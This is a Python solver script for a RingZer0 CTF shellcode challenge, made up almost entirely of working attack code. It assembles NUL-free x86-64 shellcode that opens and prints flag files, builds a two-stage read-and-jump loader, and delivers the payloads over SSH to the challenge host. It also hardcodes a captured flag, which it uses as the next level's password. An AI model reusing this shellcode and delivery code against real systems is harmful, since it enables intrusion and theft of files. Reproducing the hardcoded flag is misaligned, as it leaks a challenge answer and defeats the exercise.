#!/usr/bin/env python3
import re
import subprocess
import sys
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10127
FLAG_RE = re.compile(rb"FLAG-[A-Za-z0-9_{}@!#$%^&*().,+=:/?<>~-]+")


def asm_bytes(source):
    return subprocess.check_output(
        [
            "python3",
            "-c",
            "from pwn import *; import sys; context.arch='amd64'; sys.stdout.buffer.write(asm(sys.stdin.read()))",
        ],
        input=source.encode(),
    )


def payload_open_read_write(path):
    parts = []
    b = path.encode() + b"\x00"
    while b:
        chunk, b = b[-8:], b[:-8]
        val = int.from_bytes(chunk.ljust(8, b"\x00"), "little")
        parts.append((chunk, val))
    pushes = "\n".join(f"mov rbx, 0x{val:016x}; push rbx" for _, val in parts)
    return asm_bytes(
        f"""
        xor eax, eax
        push rax
        {pushes}
        mov rdi, rsp
        sub esi, esi
        xor edx, edx
        push 2
        pop rax
        syscall
        mov rdi, rax
        mov rsi, rsp
        xor edx, edx
        mov dh, 4
        sub eax, eax
        syscall
        mov rdx, rax
        push 1
        pop rdi
        xor eax, eax
        mov al, 1
        syscall
        xor edi, edi
        push 60
        pop rax
        syscall
        """
    )


def payload_compact_relative_sendfile(filename):
    if not re.fullmatch(r"level[0-9]\.flag", filename):
        raise ValueError(filename)
    level_digit = filename[5:6]
    # The service starts in /home/levelN. Keep the pathname inline after the
    # code with ',' instead of '.', then patch it in-place. No literal NULs.
    return asm_bytes(
        f"""
        jmp path
        start:
        pop rdi
        inc byte ptr [rdi+6]
        sub esi, esi
        push 2
        pop rax
        syscall
        xchg edi, eax
        push rsp
        pop rsi
        push 0x60
        pop rdx
        sub eax, eax
        syscall
        push 1
        pop rdi
        xchg edx, eax
        push 1
        pop rax
        syscall
        path:
        call start
        .ascii "level{level_digit},flag"
        """
    )


def run_shellcode(user, password, shellcode, raw_after=b""):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        PORT,
        user,
        password,
        look_for_keys=False,
        allow_agent=False,
        timeout=8,
        banner_timeout=8,
        auth_timeout=8,
    )
    chan = client.invoke_shell(width=120, height=40)
    chan.settimeout(0.0)
    buf = b""
    deadline = time.time() + 8
    while time.time() < deadline and b"shellcode>" not in buf:
        if chan.recv_ready():
            buf += chan.recv(4096)
        else:
            time.sleep(0.05)
    if b"shellcode>" not in buf:
        client.close()
        raise RuntimeError(f"no shellcode prompt for {user}: {buf!r}")
    escaped = b"".join(f"\\x{x:02x}".encode() for x in shellcode)
    chan.send(escaped + b"\n")
    if raw_after:
        time.sleep(0.2)
        chan.send(raw_after)
    out = b""
    deadline = time.time() + 6
    while time.time() < deadline:
        if chan.recv_ready():
            out += chan.recv(4096)
        elif chan.exit_status_ready():
            break
        else:
            time.sleep(0.05)
    client.close()
    return buf + out


def solve(user, password, paths):
    for path in paths:
        sc = payload_open_read_write(path)
        print(f"[*] {user} trying {path} shellcode_len={len(sc)}")
        print("[*] shellcode_hex=" + "".join(f"\\x{x:02x}" for x in sc))
        out = run_shellcode(user, password, sc)
        print(out.decode("latin-1", errors="replace"))
        m = FLAG_RE.search(out)
        if m:
            flag = m.group(0).decode()
            print(f"[+] {user} {path} {flag}")
            return flag
    raise RuntimeError(f"no flag for {user}")


def solve_staged(user, password, paths):
    stage1 = asm_bytes(
        """
        jmp after
        loader:
            pop rsi
            xor eax, eax
            xor edi, edi
            mov dl, 0x7f
            syscall
            jmp rsi
        after:
            call loader
        """
    )
    print(f"[*] staged loader len={len(stage1)} hex=" + "".join(f"\\x{x:02x}" for x in stage1))
    for path in paths:
        stage2 = payload_open_read_write(path)
        print(f"[*] {user} staged trying {path} stage2_len={len(stage2)}")
        out = run_shellcode(user, password, stage1, stage2)
        print(out.decode("latin-1", errors="replace"))
        m = FLAG_RE.search(out)
        if m:
            flag = m.group(0).decode()
            print(f"[+] {user} {path} {flag}")
            return flag
    raise RuntimeError(f"no staged flag for {user}")


def solve_compact(user, password, filename):
    sc = payload_compact_relative_sendfile(filename)
    print(f"[*] {user} compact trying {filename} len={len(sc)}")
    print("[*] compact_hex=" + "".join(f"\\x{x:02x}" for x in sc))
    out = run_shellcode(user, password, sc)
    print(out.decode("latin-1", errors="replace"))
    m = FLAG_RE.search(out)
    if not m:
        raise RuntimeError(f"compact payload got no flag for {user}")
    flag = m.group(0).decode()
    print(f"[+] {user} {filename} {flag}")
    return flag


if __name__ == "__main__":
    level1_flag = "FLAG-1Ql864uTj8pY2470t85VX42q1B"
    level2_flag = solve_compact("level2", level1_flag, "level2.flag")
    level3_flag = solve_compact("level3", level2_flag, "level3.flag")
    print(f"LEVEL2_FLAG={level2_flag}")
    print(f"LEVEL3_FLAG={level3_flag}")
